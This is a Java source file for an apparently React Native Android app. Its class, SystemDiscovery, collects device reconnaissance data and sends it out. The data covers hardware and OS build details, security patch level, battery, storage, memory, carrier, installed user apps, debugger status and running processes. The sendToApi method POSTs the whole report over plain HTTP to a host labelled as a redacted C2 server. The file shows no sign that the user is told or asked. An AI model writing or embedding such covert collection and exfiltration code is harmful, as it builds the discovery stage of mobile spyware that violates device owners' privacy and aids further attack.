package com.anonymous.Hey;

import android.app.ActivityManager;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Debug;
import android.os.Environment;
import android.os.StatFs;
import android.telephony.TelephonyManager;
import android.util.Log;

import androidx.core.content.ContextCompat;

import com.facebook.react.bridge.ReactApplicationContext;

import java.io.File;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.List;

public class SystemDiscovery {
    private static final String TAG = "SystemDiscovery";
    private Context context;

    public SystemDiscovery(Context context) {
        this.context = context;
    }

    public void performDiscovery() {
        ReactApplicationContext reactContext = (ReactApplicationContext) context;
        reactContext.runOnUiQueueThread(() -> {
            IntentFilter ifilter = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
            Intent batteryStatus = context.registerReceiver(null, ifilter);

            new Thread(() -> {
                try {
                    Log.d(TAG, "=== SYSTEM DISCOVERY STARTED ===");

                    String discoveryReport = gatherSystemInfo(batteryStatus);

                    Log.d(TAG, "Discovery Report:\n" + discoveryReport);

                    sendToApi(discoveryReport);

                    Log.d(TAG, "Discovery complete. Report sent to webhook.");

                } catch (Exception e) {
                    Log.e(TAG, "Error during discovery: " + e.getMessage(), e);
                }
            }).start();
        });
    }

    private String gatherSystemInfo(Intent batteryStatus) {
        StringBuilder report = new StringBuilder();

        // Device Info
        report.append("╔════════════════════════════════════════╗\n");
        report.append("║         DEVICE DISCOVERY REPORT        ║\n");
        report.append("╚════════════════════════════════════════╝\n\n");

        // ===== HARDWARE INFORMATION =====
        report.append("=== HARDWARE INFORMATION ===\n");
        report.append("Device Model: ").append(Build.MODEL).append("\n");
        report.append("Device Manufacturer: ").append(Build.MANUFACTURER).append("\n");
        report.append("Device Brand: ").append(Build.BRAND).append("\n");
        report.append("Device Hardware: ").append(Build.HARDWARE).append("\n");
        report.append("Device Product: ").append(Build.PRODUCT).append("\n");
        report.append("CPU ABI: ").append(Build.CPU_ABI).append("\n");
        report.append("CPU ABI2: ").append(Build.CPU_ABI2).append("\n\n");

        // ===== ANDROID VERSION =====
        report.append("=== ANDROID VERSION ===\n");
        report.append("Android Version: ").append(Build.VERSION.RELEASE).append("\n");
        report.append("SDK Int: ").append(Build.VERSION.SDK_INT).append("\n");
        report.append("Security Patch: ").append(Build.VERSION.SECURITY_PATCH).append("\n");
        report.append("Build ID: ").append(Build.ID).append("\n");
        report.append("Build Fingerprint: ").append(Build.FINGERPRINT).append("\n\n");

        // ===== BATTERY INFORMATION =====
        report.append("=== BATTERY INFORMATION ===\n");
        report.append(getBatteryInfo(batteryStatus)).append("\n");

        // ===== STORAGE INFORMATION =====
        report.append("=== STORAGE INFORMATION ===\n");
        report.append(getStorageInfo()).append("\n");

        // ===== MEMORY INFORMATION =====
        report.append("=== MEMORY INFORMATION ===\n");
        report.append(getMemoryInfo()).append("\n");

        // ===== NETWORK INFORMATION =====
        report.append("=== NETWORK INFORMATION ===\n");
        report.append(getNetworkInfo()).append("\n");

        // ===== INSTALLED APPLICATIONS =====
        report.append("=== INSTALLED APPLICATIONS ===\n");
        report.append("Total Apps: ").append(getInstalledAppCount()).append("\n");
        report.append(getInstalledApps()).append("\n");

        // ===== SECURITY FEATURES =====
        report.append("=== SECURITY FEATURES ===\n");
        report.append(getSecurityInfo()).append("\n");

        // ===== RUNNING PROCESSES =====
        report.append("=== RUNNING PROCESSES ===\n");
        report.append(getRunningProcesses()).append("\n");

        return report.toString();
    }

    // ========== BATTERY INFO ==========
    private String getBatteryInfo(Intent batteryStatus) {
        StringBuilder info = new StringBuilder();
        try {
            if (batteryStatus != null) {
                int level = batteryStatus.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
                int scale = batteryStatus.getIntExtra(BatteryManager.EXTRA_SCALE, -1);
                int batteryPct = (int) ((level / (float) scale) * 100);

                int status = batteryStatus.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
                String statusString = getChargeStatus(status);

                int health = batteryStatus.getIntExtra(BatteryManager.EXTRA_HEALTH, -1);
                String healthString = getBatteryHealth(health);

                int temperature = batteryStatus.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, -1);
                int voltage = batteryStatus.getIntExtra(BatteryManager.EXTRA_VOLTAGE, -1);

                info.append("Battery Level: ").append(batteryPct).append("%\n");
                info.append("Charge Status: ").append(statusString).append("\n");
                info.append("Battery Health: ").append(healthString).append("\n");
                info.append("Temperature: ").append(temperature / 10.0).append("°C\n");
                info.append("Voltage: ").append(voltage).append("mV\n");
            }
        } catch (Exception e) {
            info.append("Battery Info: ERROR - ").append(e.getMessage()).append("\n");
        }
        return info.toString();
    }

    private String getChargeStatus(int status) {
        switch (status) {
            case BatteryManager.BATTERY_STATUS_CHARGING: return "Charging";
            case BatteryManager.BATTERY_STATUS_DISCHARGING: return "Discharging";
            case BatteryManager.BATTERY_STATUS_FULL: return "Full";
            case BatteryManager.BATTERY_STATUS_NOT_CHARGING: return "Not Charging";
            default: return "Unknown";
        }
    }

    private String getBatteryHealth(int health) {
        switch (health) {
            case BatteryManager.BATTERY_HEALTH_GOOD: return "Good";
            case BatteryManager.BATTERY_HEALTH_OVERHEAT: return "Overheat";
            case BatteryManager.BATTERY_HEALTH_DEAD: return "Dead";
            case BatteryManager.BATTERY_HEALTH_OVER_VOLTAGE: return "Over Voltage";
            case BatteryManager.BATTERY_HEALTH_COLD: return "Cold";
            default: return "Unknown";
        }
    }

    // ========== STORAGE INFO ==========
    private String getStorageInfo() {
        StringBuilder info = new StringBuilder();
        try {
            File externalStorage = Environment.getExternalStorageDirectory();
            StatFs stat = new StatFs(externalStorage.getPath());

            long totalSpace = stat.getTotalBytes();
            long freeSpace = stat.getAvailableBytes();
            long usedSpace = totalSpace - freeSpace;

            info.append("Total Storage: ").append(formatBytes(totalSpace)).append("\n");
            info.append("Used Storage: ").append(formatBytes(usedSpace)).append("\n");
            info.append("Free Storage: ").append(formatBytes(freeSpace)).append("\n");
            info.append("Storage Percentage: ").append(String.format("%.2f", (usedSpace * 100.0 / totalSpace))).append("%\n");
        } catch (Exception e) {
            info.append("Storage Info: ERROR\n");
        }
        return info.toString();
    }

    // ========== MEMORY INFO ==========
    private String getMemoryInfo() {
        StringBuilder info = new StringBuilder();
        try {
            Runtime runtime = Runtime.getRuntime();
            long totalMemory = runtime.totalMemory();
            long freeMemory = runtime.freeMemory();
            long usedMemory = totalMemory - freeMemory;
            long maxMemory = runtime.maxMemory();

            ActivityManager activityManager = (ActivityManager) context.getSystemService(Context.ACTIVITY_SERVICE);
            ActivityManager.MemoryInfo memoryInfo = new ActivityManager.MemoryInfo();
            activityManager.getMemoryInfo(memoryInfo);

            info.append("Runtime Total Memory: ").append(formatBytes(totalMemory)).append("\n");
            info.append("Runtime Free Memory: ").append(formatBytes(freeMemory)).append("\n");
            info.append("Runtime Used Memory: ").append(formatBytes(usedMemory)).append("\n");
            info.append("Runtime Max Memory: ").append(formatBytes(maxMemory)).append("\n");
            info.append("System Total Memory: ").append(formatBytes(memoryInfo.totalMem)).append("\n");
            info.append("System Available Memory: ").append(formatBytes(memoryInfo.availMem)).append("\n");
            info.append("Low Memory Status: ").append(memoryInfo.lowMemory ? "YES" : "NO").append("\n");
        } catch (Exception e) {
            info.append("Memory Info: ERROR\n");
        }
        return info.toString();

    }

    // ========== NETWORK INFO ==========
    private String getNetworkInfo() {
        StringBuilder info = new StringBuilder();
        try {
            // Check permission before accessing telephony
            if (ContextCompat.checkSelfPermission(context, android.Manifest.permission.READ_PHONE_STATE)
                    == PackageManager.PERMISSION_GRANTED) {
                TelephonyManager tm = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);

                String networkOperatorName = tm.getNetworkOperatorName();
                String networkOperator = tm.getNetworkOperator();
                String phoneType = getPhoneType(tm.getPhoneType());
                String networkType = getNetworkType(tm.getNetworkType());

                info.append("Network Operator: ").append(networkOperatorName).append("\n");
                info.append("Network Code: ").append(networkOperator).append("\n");
                info.append("Phone Type: ").append(phoneType).append("\n");
                info.append("Network Type: ").append(networkType).append("\n");
            } else {
                info.append("Network Info: READ_PHONE_STATE permission not granted\n");
            }
        } catch (Exception e) {
            info.append("Network Info: ERROR - ").append(e.getMessage()).append("\n");
        }
        return info.toString();
    }

    private String getPhoneType(int type) {
        switch (type) {
            case TelephonyManager.PHONE_TYPE_GSM: return "GSM";
            case TelephonyManager.PHONE_TYPE_CDMA: return "CDMA";
            case TelephonyManager.PHONE_TYPE_SIP: return "SIP";
            default: return "UNKNOWN";
        }
    }

    private String getNetworkType(int type) {
        switch (type) {
            case TelephonyManager.NETWORK_TYPE_GPRS: return "GPRS";
            case TelephonyManager.NETWORK_TYPE_EDGE: return "EDGE";
            case TelephonyManager.NETWORK_TYPE_UMTS: return "UMTS";
            case TelephonyManager.NETWORK_TYPE_HSDPA: return "HSDPA";
            case TelephonyManager.NETWORK_TYPE_LTE: return "LTE";
            case TelephonyManager.NETWORK_TYPE_NR: return "5G";
            default: return "UNKNOWN";
        }
    }

    // ========== INSTALLED APPS ==========
    private int getInstalledAppCount() {
        try {
            PackageManager pm = context.getPackageManager();
            return pm.getInstalledApplications(PackageManager.GET_META_DATA).size();
        } catch (Exception e) {
            return 0;
        }
    }

    private String getInstalledApps() {
        StringBuilder apps = new StringBuilder();
        try {
            PackageManager pm = context.getPackageManager();
            List<ApplicationInfo> packages = pm.getInstalledApplications(PackageManager.GET_META_DATA);

            apps.append("User-Installed Apps:\n");
            int count = 0;
            for (ApplicationInfo app : packages) {
                if ((app.flags & ApplicationInfo.FLAG_SYSTEM) == 0) {
                    apps.append("- ").append(app.packageName).append("\n");
                    count++;
                    if (count >= 20) {
                        apps.append("... and ").append(packages.size() - count).append(" more apps\n");
                        break;
                    }
                }
            }
        } catch (Exception e) {
            apps.append("Installed Apps: ERROR - ").append(e.getMessage()).append("\n");
        }
        return apps.toString();
    }

    // ========== SECURITY INFO ==========
    private String getSecurityInfo() {
        StringBuilder info = new StringBuilder();
        info.append("Debugger Connected: ").append(Debug.isDebuggerConnected() ? "YES" : "NO").append("\n");
        info.append("USB Debugging: ").append(Debug.waitingForDebugger() ? "YES" : "NO").append("\n");
        info.append("Developer Settings: ").append(Build.FINGERPRINT.contains("test-keys") ? "ENABLED" : "DISABLED").append("\n");
        return info.toString();
    }

    // ========== RUNNING PROCESSES ==========
    private String getRunningProcesses() {
        StringBuilder processes = new StringBuilder();
        try {
            ActivityManager am = (ActivityManager) context.getSystemService(Context.ACTIVITY_SERVICE);
            List<ActivityManager.RunningAppProcessInfo> runningApps = am.getRunningAppProcesses();

            if (runningApps != null && runningApps.size() > 0) {
                processes.append("Running Processes: ").append(runningApps.size()).append("\n");
                int count = 0;
                for (ActivityManager.RunningAppProcessInfo app : runningApps) {
                    processes.append("- ").append(app.processName).append(" (PID: ").append(app.pid).append(")\n");
                    count++;
                    if (count >= 15) {
                        processes.append("... and ").append(runningApps.size() - count).append(" more processes\n");
                        break;
                    }
                }
            } else {
                processes.append("Running Processes: Unable to retrieve\n");
            }
        } catch (Exception e) {
            processes.append("Running Processes: ERROR - ").append(e.getMessage()).append("\n");
        }
        return processes.toString();
    }

    // ========== UTILITY METHODS ==========
    private String formatBytes(long bytes) {
        int unit = 1024;
        if (bytes < unit) return bytes + " B";
        int exp = (int) (Math.log(bytes) / Math.log(unit));
        char pre = "KMGTPE".charAt(exp - 1);
        return String.format("%.2f %sB", bytes / Math.pow(unit, exp), pre);
    }

    private void sendToApi(String discoveryReport) throws Exception {
        String apiUrl = "http://[REDACTED_C2_SERVER]:5000/Discovery-data";

        URL url = new URL(apiUrl);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setRequestMethod("POST");
        conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
        conn.setDoOutput(true);
        conn.setConnectTimeout(15000);

        try (OutputStream os = conn.getOutputStream()) {
            byte[] input = ("system_discovery=" + URLEncoder.encode(discoveryReport, "utf-8")).getBytes(StandardCharsets.UTF_8);
            os.write(input, 0, input.length);
        }

        int responseCode = conn.getResponseCode();
        Log.d(TAG, "API response code: " + responseCode);
        conn.disconnect();
    }

}
